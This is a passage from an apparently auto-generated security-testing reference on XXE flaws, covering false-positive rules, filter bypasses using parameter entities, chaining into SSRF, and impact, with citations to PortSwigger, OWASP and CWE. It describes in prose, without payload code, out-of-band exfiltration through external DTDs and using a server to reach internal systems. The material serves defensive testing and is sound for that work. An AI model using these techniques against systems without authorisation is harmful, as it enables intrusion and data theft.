- *Evidence:* high_confidence — [bishopfox.com](https://bishopfox.com/blog/phpspreadsheet-versions1.5.0-xxe-advisory); [portswigger.net](https://portswigger.net/web-security/xxe/blind); [snyk.io](https://snyk.io/blog/find-and-fix-xml-entity-vulnerabilities/)

**A parser configured with network access disabled is not thereby safe against XXE, because a file:// or relative entity reference needs no network and the local-file read is the higher-value impact; a tester who stops at the network probe will miss it.**

Mechanism: A parser configured with network access disabled is not thereby safe against XXE, because a file:// or relative entity reference needs no network and the local-file read is the higher-value impact; a tester who stops at the network probe will miss it. How to apply it in the field: treat this as the fp_rule it is — a hunter must be able to state the concrete observation that demonstrates it, with a request and response in hand, before the finding is reportable. Boundary of the rule: The rule is wrong when entity resolution is disabled outright — not merely network-restricted — because with resolve_entities off the external entity is never substituted and neither local nor remote disclosure is possible; the network flag alone is the insufficient control, the resolution flag is the effective one.

- *Disproof:* The rule is wrong when entity resolution is disabled outright — not merely network-restricted — because with resolve_entities off the external entity is never substituted and neither local nor remote disclosure is possible; the network flag alone is the insufficient control, the resolution flag is the effective one.
- *Evidence:* high_confidence — [lxml.de](https://lxml.de/parsing.html); [php.net](https://www.php.net/manual/en/function.simplexml-load-string.php); [portswigger.net](https://portswigger.net/web-security/xxe/blind)

**A parsed document that returned 200 with a defined entity reflected in the output is not an XXE finding; the entity may have been expanded from the document's own internal DTD, which is normal XML processing, and the flaw requires the parser to resolve a reference to an external resource or a local file.**

Mechanism: A parsed document that returned 200 with a defined entity reflected in the output is not an XXE finding; the entity may have been expanded from the document's own internal DTD, which is normal XML processing, and the flaw requires the parser to resolve a reference to an external resource or a local file. How to apply it in the field: treat this as the fp_rule it is — a hunter must be able to state the concrete observation that demonstrates it, with a request and response in hand, before the finding is reportable. Boundary of the rule: The rule is wrong when the reflected value could only have come from outside the submitted document — a system property, a well-known file path, or a uniquely identifying marker the tester planted out of band — because then the internal-definition explanation is excluded and an external resolution actually occurred.

- *Disproof:* The rule is wrong when the reflected value could only have come from outside the submitted document — a system property, a well-known file path, or a uniquely identifying marker the tester planted out of band — because then the internal-definition explanation is excluded and an external resolution actually occurred.
- *Evidence:* high_confidence — [lxml.de](https://lxml.de/FAQ.html); [portswigger.net](https://portswigger.net/web-security/xxe/blind); [tomcat.apache.org](https://tomcat.apache.org/security-8.html)

## 6. Known bypasses

_Filters and controls that have defeated the techniques above. Treat these as the reason a naive test fails, not as proof of safety._

**Configuring the entity policy on the application's own XML parser call does not cover the parsers a framework or container instantiate internally for XSLT, tag library descriptors, JSP documents or configuration files, so those secondary parsers can bypass the entity limits the application believes it set.**

Mechanism: Configuring the entity policy on the application's own XML parser call does not cover the parsers a framework or container instantiate internally for XSLT, tag library descriptors, JSP documents or configuration files, so those secondary parsers can bypass the entity limits the application believes it set. How to apply it in the field: treat this as the bypass it is — a hunter must be able to state the concrete observation that demonstrates it, with a request and response in hand, before the finding is reportable. Boundary of the rule: The rule is false when the framework's internal parsers are the same configured object the application controls, or when the container or library applies a process-wide default that the application cannot override in either direction; then there is only one parser and the endpoint-level configuration does govern it.

- *Disproof:* The rule is false when the framework's internal parsers are the same configured object the application controls, or when the container or library applies a process-wide default that the application cannot override in either direction; then there is only one parser and the endpoint-level configuration does govern it.
- *Evidence:* high_confidence — [lxml.de](https://lxml.de/parsing.html); [portswigger.net](https://portswigger.net/web-security/xxe); [tomcat.apache.org](https://tomcat.apache.org/security-8.html)

**Defenses that block ampersand-based entity references can be bypassed with XML parameter entities, which are declared with % and referenced with %; and are evaluated inside the DTD rather than as data values.**

When a hardened parser rejects external general entities but still processes DTDs, attackers can use XML parameter entities, declared as <!ENTITY % name ...> and referenced as %name;, because these are only ever referenced inside the DTD, not as reflected data values. PortSwigger's blind-XXE guidance demonstrates out-of-band detection via a parameter entity that triggers a DNS lookup and HTTP request to the attacker's domain, and shows that this approach works even when normal entity syntax is blocked.

- *Disproof:* Parameter-entity techniques fail if the parser disables DTD processing entirely or refuses to resolve external DTDs, and they are useless against applications that ignore DOCTYPE elements or never parse DTDs.
- *Evidence:* high_confidence — [cheatsheetseries.owasp.org](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html); [portswigger.net](https://portswigger.net/web-security/xxe/blind)

## 7. Chaining

_How this class escalates when combined with others. Each step is anchored to a promoted item._

**CWE-611 (XXE) and CWE-918 (SSRF) are closely related weaknesses that chain: XXE can be leveraged as an SSRF primitive, using the vulnerable parser to forge outbound requests against internal systems the attacker cannot reach directly.**

The CWE-611 relationship section states that CWE-611 and CWE-918 (SSRF) are closely related because they both involve web-related technologies and can launch outbound requests to unexpected destinations. In practice, an XXE that defines an external entity from an http:// URL makes the server request that URL; a blind XXE with a malicious external DTD then turns the same parsing primitive into an outbound data exfiltration channel.

- *Disproof:* If the application does not process DTDs or the parser blocks all external URIs, the XXE primitive cannot be chained to SSRF or data exfiltration, and CWE-611 mapping would not apply to a DTD-less parser.
- *Evidence:* high_confidence — [cheatsheetseries.owasp.org](https://cheatsheetseries.owasp.org/cheatsheets/XML_External_Entity_Prevention_Cheat_Sheet.html); [cwe.mitre.org](https://cwe.mitre.org/data/definitions/611.html)

## 8. Impact

_What is actually demonstrable, and what to stop claiming._

**XXE external entities that use http:// URIs force the server to make outbound requests, enabling SSRF against internal systems, internal port scanning, and use of the server's trust relationship to bypass firewalls.**

Aside from file retrieval, the main impact of XXE is SSRF: by defining an external entity with a URL you want to target and referencing it in a data value, you gain two-way interaction with the back-end system when the entity is reflected; otherwise you can still perform blind SSRF. CWE-611 states that a crafted DTD using URIs with schemes such as http:// forces the application to make outgoing HTTP requests to servers the attacker cannot reach directly, which can bypass firewall restrictions, hide the source of attacks such as port scanning, or otherwise leverage the server's trust relationship with other entities.

- *Disproof:* If the parser refuses HTTP(S) external entities and disables file:// entities, or the server lacks outbound network access, the SSRF impact is not exploitable; and if responses to the triggered requests are not observable, blind SSRF becomes a harder signal that requires out-of-band detection.
- *Evidence:* high_confidence — [cwe.mitre.org](https://cwe.mitre.org/data/definitions/611.html); [portswigger.net](https://portswigger.net/web-security/xxe)

---

*Generated from the evidence base. Where this file and the database disagree, the database is correct.*
